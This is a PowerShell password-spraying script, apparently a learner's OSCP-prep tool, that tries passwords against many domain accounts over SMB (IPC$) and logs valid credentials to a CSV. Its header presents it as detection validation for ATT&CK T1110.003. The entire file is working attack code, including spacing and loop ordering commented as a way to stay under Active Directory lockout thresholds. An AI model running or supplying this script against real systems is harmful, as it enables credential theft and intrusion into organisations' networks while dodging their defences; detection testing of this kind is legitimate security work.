# D1n0 🦖
# Pre-OSCP | Creado con ayuda de IA

# SMB-PasswordSpray.ps1
# Password spraying contra SMB (IPC$) para validacion de deteccion T1110.003 (Atomic Red Team).
# Genera intentos de autenticacion NTLM/Kerberos reales contra el host objetivo via New-SmbMapping.

[CmdletBinding()]
param(
    [Parameter(Mandatory = $true)]
    [string]$UserList,

    [Parameter(Mandatory = $true)]
    [string]$Domain,

    [Parameter(Mandatory = $true)]
    [string]$Target,

    [Parameter(Mandatory = $false)]
    [string]$Password,

    [Parameter(Mandatory = $false)]
    [string]$PasswordList,

    [Parameter(Mandatory = $false)]
    [int]$DelaySeconds = 30,

    [Parameter(Mandatory = $false)]
    [string]$OutFile = "smb-spray-results_$(Get-Date -Format 'yyyyMMdd_HHmmss').csv"
)

if (-not $Password -and -not $PasswordList) {
    Write-Error "Indica -Password o -PasswordList"
    exit 1
}
if ($Password -and $PasswordList) {
    Write-Error "Usa -Password o -PasswordList, no ambos"
    exit 1
}
if (-not (Test-Path $UserList)) {
    Write-Error "No se encuentra el fichero de usuarios: $UserList"
    exit 1
}

$users = Get-Content -Path $UserList | Where-Object { $_.Trim() -ne "" }

if ($PasswordList) {
    if (-not (Test-Path $PasswordList)) {
        Write-Error "No se encuentra el fichero de passwords: $PasswordList"
        exit 1
    }
    $passwords = Get-Content -Path $PasswordList | Where-Object { $_.Trim() -ne "" }
} else {
    $passwords = @($Password)
}

$results = @()
$share = "\\$Target\IPC$"

Write-Host "[*] Password spray SMB contra $Target ($($users.Count) usuarios x $($passwords.Count) password(s), delay ${DelaySeconds}s)"

# password por fuera, usuario por dentro: evita repetir intentos consecutivos sobre la misma
# cuenta y reparte los fallos en el tiempo para no disparar el umbral de lockout de AD
foreach ($pass in $passwords) {
    foreach ($user in $users) {

        # el fichero de usuarios viene en formato nombre.apellido@dominio, aqui solo interesa el sam
        $samAccount = $user.Split('@')[0]
        $fullUser = "$Domain\$samAccount"

        $timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
        $status = "UNKNOWN"

        try {
            New-SmbMapping -RemotePath $share -UserName $fullUser -Password $pass -Persistent $false -ErrorAction Stop | Out-Null
            $status = "VALID"
            Write-Host "[+] $fullUser : $pass -> VALIDO" -ForegroundColor Green
            Remove-SmbMapping -RemotePath $share -Force -ErrorAction SilentlyContinue
        }
        catch {
            $msg = $_.Exception.Message
            if ($msg -match "1909|locked") {
                $status = "LOCKED_OUT"
                Write-Host "[!] $fullUser -> cuenta bloqueada" -ForegroundColor Yellow
            }
            elseif ($msg -match "1331|disabled") {
                $status = "DISABLED"
                Write-Host "[!] $fullUser -> cuenta deshabilitada" -ForegroundColor Yellow
            }
            elseif ($msg -match "1326|incorrect") {
                $status = "INVALID"
            }
            elseif ($msg -match "53|network path was not found|System error 53") {
                $status = "UNREACHABLE"
                Write-Host "[-] $Target inalcanzable, abortando" -ForegroundColor Red
            }
            else {
                $status = "ERROR: $msg"
            }
        }

        $results += [PSCustomObject]@{
            Timestamp = $timestamp
            Target    = $Target
            User      = $fullUser
            Password  = $pass
            Status    = $status
        }

        if ($status -eq "UNREACHABLE") {
            $results | Export-Csv -Path $OutFile -NoTypeInformation -Encoding UTF8
            exit 1
        }

        Start-Sleep -Seconds $DelaySeconds
    }
}

$results | Export-Csv -Path $OutFile -NoTypeInformation -Encoding UTF8
Write-Host "[*] Resultados guardados en $OutFile"
$valid = $results | Where-Object { $_.Status -eq "VALID" }
Write-Host "[*] Credenciales validas encontradas: $($valid.Count)"
